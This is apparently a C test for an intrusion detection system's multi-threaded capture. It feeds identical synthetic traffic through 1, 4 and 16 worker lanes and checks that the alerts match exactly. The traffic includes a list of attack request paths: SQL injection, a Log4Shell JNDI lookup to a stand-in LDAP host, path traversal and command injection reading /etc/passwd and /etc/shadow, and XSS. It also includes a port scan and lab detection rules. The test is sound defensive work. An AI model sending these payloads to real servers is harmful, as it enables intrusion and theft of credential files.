/*
 * Several threads and one thread say the same.
 *
 * A mix of ordinary traffic and attacks goes through the capture code twice and more: once as on a
 * quiet network, then through capture_lanes.h with 1, 4 and 16 workers. Every alert has to be the
 * same, in the same order, to the letter.
 */
#include "siphon.c"
#include "lab.h"
#include "text_find.h"

#include <sys/wait.h>

#define PC   "192.168.50.41"
#define NAS  "192.168.50.20"
#define OUT1 "198.51.100.7"

/* ---- the lanes alone ---- */
typedef struct { int id; unsigned h; } Num;
static int g_next, g_wrong, g_slots;
static void *num_new(void) { g_slots++; return calloc(1, sizeof(Num)); }
static void num_free(void *p) { g_slots--; free(p); }
static void num_work(void *p) {
    Num *n = p;
    unsigned h = (unsigned)n->id;
    for (int i = 0; i < 50 + (n->id * 7919) % 3000; i++) h = h * 1103515245u + 12345u;      /* some take long */
    n->h = h | 1;
}
static void num_judge(void *p) { Num *n = p; g_wrong += n->id != g_next++ || !n->h; n->h = 0; }

static void lanes_alone(void) {
    lab_section("the order of arrival is kept");
    static const LaneOps ops = {num_new, num_free, num_work, num_judge};
    for (int w = 1; w <= 16; w *= 2) {
        g_next = g_wrong = 0;
        CaptureLanes *l = lanes_open(w, &ops);
        int sent = 0;
        for (int round = 0; round < 60; round++) {
            for (int i = 0; i < round * 11 % 200; i++) { ((Num *)lanes_next(l))->id = sent++; lanes_push(l); }
            if (round % 3 == 0) lanes_send(l);
            if (round % 7 == 0) { lanes_drain(l); g_wrong += lanes_busy(l) || g_next != sent; }
        }
        double judge = 0, worker = 0;
        lanes_cpu(l, &judge, &worker);
        ((Num *)lanes_next(l))->id = sent++;
        lanes_push(l);                                   /* closing takes along what is not sent yet */
        lanes_close(l);
        LAB_CHECK(g_next == sent && !g_wrong && !g_slots, "%d workers: %d of %d in order, %d wrong, %d slots left", w, g_next, sent, g_wrong, g_slots);
    }
    LAB_CHECK(!lanes_open(0, &ops), "without workers there are no lanes");
}

/* ---- the same traffic ---- */
static long g_us;
static void put(const uint8_t *f, int n) {
    struct pcap_pkthdr h = {.ts = {1767600000, g_us++ % 1000000}, .caplen = (bpf_u_int32)n, .len = (bpf_u_int32)n};
    packet_arrived(&h, f, 0);
}

static int frame(uint8_t *f, const char *s, const char *d, int proto, int ident, int frag, const uint8_t *l4, int n) {
    memset(f, 0, 34);
    f[0] = 2; f[5] = (uint8_t)atoi(strrchr(d, '.') + 1); f[6] = 2; f[11] = (uint8_t)atoi(strrchr(s, '.') + 1);
    f[10] = strncmp(s, "192.168.50.", 11) ? 9 : 0; f[4] = strncmp(d, "192.168.50.", 11) ? 9 : 0;
    f[12] = 8;
    uint8_t *ip = f + 14;
    ip[0] = 0x45; ip[2] = (uint8_t)((20 + n) >> 8); ip[3] = (uint8_t)(20 + n); ip[4] = (uint8_t)(ident >> 8); ip[5] = (uint8_t)ident;
    ip[6] = (uint8_t)(frag >> 8); ip[7] = (uint8_t)frag; ip[8] = 64; ip[9] = (uint8_t)proto;
    inet_pton(AF_INET, s, ip + 12);
    inet_pton(AF_INET, d, ip + 16);
    memcpy(ip + 20, l4, (size_t)n);
    return 34 + n;
}

enum { F = 1, S = 2, R = 4, P = 8, A = 16 };
static int seg(uint8_t *l4, int sp, int dp, uint32_t seq, int flags, const void *data, int n) {
    memset(l4, 0, 20);
    l4[0] = (uint8_t)(sp >> 8); l4[1] = (uint8_t)sp; l4[2] = (uint8_t)(dp >> 8); l4[3] = (uint8_t)dp;
    l4[4] = (uint8_t)(seq >> 24); l4[5] = (uint8_t)(seq >> 16); l4[6] = (uint8_t)(seq >> 8); l4[7] = (uint8_t)seq;
    l4[12] = 0x50; l4[13] = (uint8_t)flags; l4[14] = 0x20;
    if (n) memcpy(l4 + 20, data, (size_t)n);
    return 20 + n;
}
static void tcp(const char *s, int sp, const char *d, int dp, uint32_t seq, int flags, const void *data, int n) {
    uint8_t l4[1600], f[1700];
    put(f, frame(f, s, d, 6, 1, 0, l4, seg(l4, sp, dp, seq, flags, data, n)));
}
static void hello(const char *c, int cp, const char *s, int sp) {
    tcp(c, cp, s, sp, 99, S, NULL, 0); tcp(s, sp, c, cp, 499, S | A, NULL, 0); tcp(c, cp, s, sp, 100, A, NULL, 0);
}

/* `how`: 0 whole, 1 in small pieces, 2 the pieces in disorder, 3 as IP fragments */
static void request(const char *c, int cp, const char *s, const char *path, int how) {
    char r[1200];
    const int n = snprintf(r, sizeof(r), "GET %s HTTP/1.1\r\nHost: shop.example\r\nUser-Agent: lab\r\nAccept: */*\r\n\r\n", path);
    hello(c, cp, s, 80);
    if (how == 3) {
        uint8_t l4[1300], f[1400];
        const int len = seg(l4, cp, 80, 100, P | A, r, n);
        for (int at = 0; at < len; at += 48) put(f, frame(f, c, s, 6, cp, at / 8 | (at + 48 < len ? 0x2000 : 0), l4 + at, len - at < 48 ? len - at : 48));
    } else {
        const int step = how ? 23 : n;
        for (int i = 0; i * step < n; i++) {
            const int k = how == 2 && (i ^ 1) * step < n ? i ^ 1 : i;
            tcp(c, cp, s, 80, 100 + (uint32_t)(k * step), P | A, r + k * step, n - k * step < step ? n - k * step : step);
        }
    }
    static const char ok[] = "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 31\r\n\r\n<a href=\"//x/../y?a=1%202+3\">ok";
    tcp(s, 80, c, cp, 500, P | A, ok, sizeof(ok) - 1);
    tcp(c, cp, s, 80, 100 + (uint32_t)n, F | A, NULL, 0);
    tcp(s, 80, c, cp, 500 + sizeof(ok) - 1, F | A, NULL, 0);
}

static void dns(const char *c, int cp, const char *name) {
    uint8_t m[300] = {0}, f[400];
    int n = 8 + 12;
    m[0] = (uint8_t)(cp >> 8); m[1] = (uint8_t)cp; m[3] = 53; m[8] = 1; m[10] = 1; m[13] = 1;
    for (const char *p = name; *p;) { const int k = (int)strcspn(p, "."); m[n++] = (uint8_t)k; memcpy(m + n, p, (size_t)k); n += k; p += k + (p[k] == '.'); }
    n++; m[n + 1] = 1; m[n + 3] = 1; n += 4;
    m[4] = (uint8_t)(n >> 8); m[5] = (uint8_t)n;
    put(f, frame(f, c, "192.168.50.1", 17, 1, 0, m, n));
}

static void traffic(void) {
    static const char *const bad[] = {
        "/item.php?id=1%27%20UNION%20ALL%20SELECT%20user,pass%20FROM%20users--", "/?q=${jndi:ldap://198.51.100.9/a}", "/../../../../etc/passwd",
        "/a/%2e%2e/%2e%2e/etc/shadow", "/cgi-bin/x?c=;cat+/etc/passwd", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "/lab-rule-one/x", "/x/%4cAB-RULE-two",
    };
    static uint8_t noise[1400];
    srand(11);
    for (size_t i = 0; i < sizeof(noise); i++) noise[i] = (uint8_t)rand();
    char a[32], p[160];
    hello(PC, 50000, OUT1, 443); hello(NAS, 445, PC, 50001);
    for (int i = 0; i < 2500; i++) {
        noise[0] = 0x17; noise[1] = noise[2] = 3;
        tcp(OUT1, 443, PC, 50000, 500 + (uint32_t)i * 1400, A, noise, 1400);                         /* a download */
        noise[0] = 0xfe;
        tcp(NAS, 445, PC, 50001, 100 + (uint32_t)i * 1400, A, noise, 1400);                          /* a file copy */
        if (i % 5 == 0) { snprintf(p, sizeof(p), "/pages/%d.html?from=news&n=%d", i, i * 7); request(PC, 30000 + i, NAS, p, i / 5 % 4); }
        if (i % 9 == 0) { snprintf(a, sizeof(a), "host%d.example.org", i % 40); dns(PC, 20000 + i, a); }
        if (i % 50 == 25) {
            const int k = i / 50;
            snprintf(a, sizeof(a), "198.51.100.%d", 20 + k);
            request(a, 40000 + i, NAS, bad[k % 8], k / 8 % 4);
        }
        if (i >= 1000 && i < 1400) tcp("192.168.50.66", 45000, NAS, 1 + i - 1000, 1, S, NULL, 0);     /* a scan */
        if (i >= 1000 && i < 1400) tcp(NAS, 1 + i - 1000, "192.168.50.66", 45000, 1, R | A, NULL, 0);
        if (i >= 1500 && i < 1600) { snprintf(a, sizeof(a), "192.168.50.%d", 100 + i - 1500); tcp("192.168.50.67", 46000, a, 445, 1, S, NULL, 0); }
    }
}

static void round_trip(int workers, const char *to) {
    char s[8];
    snprintf(s, sizeof(s), "%d", workers);
    setenv("ASHWIRE_CAPTURE_WORKERS", s, 1);
    ids_init();
    full_monitor_init();
    g_datalink_type = DLT_EN10MB;
    ids_set_network_range("192.168.50.0/24");
    ids_set_mac_context("02:00:00:00:00:0a", "02:00:00:00:00:01", "192.168.50.1", "192.168.50.10");
    ids_set_virtual_clock(1767600000.0);
    static char ip[254][20];
    const char *w[254];
    for (int i = 0; i < 254; i++) { snprintf(ip[i], sizeof(ip[i]), "192.168.50.%d", i + 1); w[i] = ip[i]; }
    ids_scope_set(w, 254);
    lanes_start();
    g_lanes_on = g_lanes != NULL;
    const double t = clock_sec(CLOCK_MONOTONIC);
    traffic();
    if (g_lanes) lanes_drain(g_lanes);
    fprintf(stderr, "%d workers: %ld packets in %.2f s\n", workers, g_us, clock_sec(CLOCK_MONOTONIC) - t);
    lanes_end();

    static IdsGuiAlert al[IDS_MAX_GUI_ALERTS];
    const int n = ids_get_alerts_snapshot(al, IDS_MAX_GUI_ALERTS);
    FILE *f = fopen(to, "w");
    for (int i = 0; f && i < n; i++) fprintf(f, "%s|%s|%d|%s|%s|%s\n", al[i].severity, al[i].sig_name, al[i].confidence, al[i].src_ip, al[i].dst_ip, al[i].description);
    FullStats st;
    full_monitor_get_stats(&st);
    if (f) { fprintf(f, "packets %lld tcp %lld dns %lld http %lld shown %d\n", st.total, st.tcp, st.dns, st.http, full_monitor_packet_count()); fclose(f); }
}

static char *slurp(const char *path) {
    FILE *f = fopen(path, "r");
    char *s = calloc(1, 1 << 20);
    if (f) { s[fread(s, 1, (1 << 20) - 1, f)] = 0; fclose(f); }
    return s;
}

int main(void) {
    lab_isolate("lab_lanes");
    lanes_alone();

    lab_section("the alerts are the same, to the letter");
    char dir[512], path[600];
    lab_path(dir, sizeof(dir), "rules");
    mkdir(dir, 0700);
    setenv("ASHWIRE_RULES_DIR", dir, 1);
    snprintf(path, sizeof(path), "%s/lab.rules", dir);
    FILE *f = fopen(path, "w");
    fputs("alert tcp any any -> any any (msg:\"LAB rule one\"; content:\"/lab-rule-one\"; sid:9000001;)\n"
          "alert tcp any any -> any any (msg:\"LAB rule two, written plainly\"; content:\"lab-rule-two\"; nocase; sid:9000002;)\n"
          "alert tcp any any -> any any (msg:\"LAB rule three, in two pieces\"; content:\"/pages/35\"; content:\"User-Agent|3a| lab\"; sid:9000003;)\n", f);
    fclose(f);
    static const int k_workers[] = {0, 1, 4, 16};
    char *first = NULL;
    for (int i = 0; i < 4; i++) {
        char name[32];
        snprintf(name, sizeof(name), "alerts-%d.txt", k_workers[i]);
        lab_path(path, sizeof(path), name);
        fflush(NULL);
        const pid_t pid = fork();
        if (!pid) { round_trip(k_workers[i], path); _exit(0); }
        int st = 0;
        waitpid(pid, &st, 0);
        char *got = slurp(path);
        if (!i) {
            first = got;
            int lines = 0;
            for (char *c = got; *c; c++) lines += *c == '\n';
            LAB_CHECK(WIFEXITED(st) && lines > 12, "one thread raises %d alerts", lines - 1);
            static const char *const want[] = {"LAB rule one", "LAB rule two", "LAB rule three", "Port Scan", "SQL Injection", "Log4Shell", "packets "};
            for (int k = 0; k < 7; k++) LAB_CHECK(strstr(got, want[k]) != NULL, "%s is among them", want[k]);
            continue;
        }
        size_t at = 0;
        while (first[at] && first[at] == got[at]) at++;
        const int same = !first[at] && !got[at];
        while (at && first[at - 1] != '\n') at--;
        LAB_CHECK(WIFEXITED(st) && !WEXITSTATUS(st) && same, "%d workers say the same", k_workers[i]);
        if (!same) printf("        here:       %.200s\n        one thread: %.200s\n", got + at, first + at);
        free(got);
    }
    free(first);
    return lab_finish();
}
